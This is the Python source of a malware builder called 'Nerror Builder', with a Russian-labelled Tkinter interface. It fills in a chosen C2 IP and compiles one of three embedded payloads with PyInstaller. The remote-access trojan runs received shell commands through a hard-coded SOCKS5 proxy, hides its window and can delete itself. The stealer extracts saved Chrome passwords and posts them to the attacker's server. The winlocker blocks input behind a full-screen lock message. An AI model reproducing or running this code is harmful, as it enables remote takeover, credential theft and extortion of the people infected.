import os
import base64
import tkinter as tk
from tkinter import messagebox, ttk
import subprocess

# Шаблоны вирусов
RAT_TEMPLATE = """
import socket, subprocess, os, sys, time
import socks
PROXY_IP = "176.53.141.25"
PROXY_PORT = 8000
PROXY_USER = "RH52Yn"
PROXY_PASS = "mZQrKo"
C2_IP = "{ip}"
C2_PORT = 4444
def connect():
    while True:
        try:
            s = socks.socksocket()
            s.set_proxy(socks.SOCKS5, PROXY_IP, PROXY_PORT, username=PROXY_USER, password=PROXY_PASS)
            s.connect((C2_IP, C2_PORT))
            while True:
                data = s.recv(1024).decode('utf-8')
                if not data: break
                if data.strip() == "uninstall":
                    bat = os.path.join(os.environ['TEMP'], "c.bat")
                    open(bat, "w").write(f"@echo off\\nping 127.0.0.1 -n 3 > nul\\ndel /f /q {sys.executable}\\ndel %~f0")
                    subprocess.Popen(bat, shell=True)
                    sys.exit()
                try:
                    out = subprocess.check_output(data, shell=True, stderr=subprocess.STDOUT, timeout=10)
                    s.send(out)
                except Exception as e:
                    s.send(str(e).encode())
        except Exception:
            time.sleep(5)
if __name__ == "__main__":
    if sys.platform == "win32":
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    connect()
"""

STEALER_TEMPLATE = """
import os, sqlite3, shutil, requests
C2_URL = "http://{ip}:5000/upload"
def get_chrome_passwords():
    try:
        path = os.path.expanduser("~") + r"\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data"
        shutil.copy2(path, "db.tmp")
        conn = sqlite3.connect("db.tmp")
        cursor = conn.cursor()
        cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
        data = ""
        for row in cursor.fetchall():
            data += f"URL: {row[0]} | User: {row[1]} | Pass: {row[2]}\\n"
        conn.close()
        os.remove("db.tmp")
        return data
    except Exception as e:
        return str(e)
def send_data():
    data = get_chrome_passwords()
    try:
        requests.post(C2_URL, data={{"data": data}})
    except: pass
if __name__ == "__main__":
    send_data()
"""

WINLOCKER_TEMPLATE = """
import ctypes, tkinter as tk
ctypes.windll.user32.BlockInput(True)
root = tk.Tk()
root.attributes("-fullscreen", True)
root.configure(bg="black")
tk.Label(root, text="ВАШ ПК ЗАБЛОКИРОВАН", fg="red", bg="black", font=("Arial", 60)).pack(expand=True)
root.mainloop()
"""

class BuilderApp(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("Nerror Builder")
        self.geometry("400x300")
        self.configure(bg="#111")
        
        tk.Label(self, text="NERROR BUILDER", fg="#9b30ff", bg="#111", font=("Arial", 16, "bold")).pack(pady=10)
        
        tk.Label(self, text="IP сервера:", fg="white", bg="#111").pack()
        self.ip_entry = tk.Entry(self)
        self.ip_entry.insert(0, "127.0.0.1")
        self.ip_entry.pack()
        
        tk.Label(self, text="Тип вируса:", fg="white", bg="#111").pack(pady=5)
        self.type_var = tk.StringVar(value="RAT")
        ttk.Combobox(self, textvariable=self.type_var, values=["RAT", "Stealer", "Winlocker"]).pack()
        
        tk.Button(self, text="СОБРАТЬ EXE", command=self.build, bg="#9b30ff", fg="white", font=("Arial", 12)).pack(pady=20)

    def build(self):
        ip = self.ip_entry.get()
        v_type = self.type_var.get()
        
        if v_type == "RAT":
            code = RAT_TEMPLATE.replace("{ip}", ip)
        elif v_type == "Stealer":
            code = STEALER_TEMPLATE.replace("{ip}", ip)
        else:
            code = WINLOCKER_TEMPLATE
            
        with open("temp_payload.py", "w", encoding="utf-8") as f:
            f.write(code)
            
        os.system("pyinstaller --onefile --noconsole temp_payload.py")
        messagebox.showinfo("Готово", f"Вирус {v_type} собран в папке dist/")

if __name__ == "__main__":
    app = BuilderApp()
    app.mainloop()
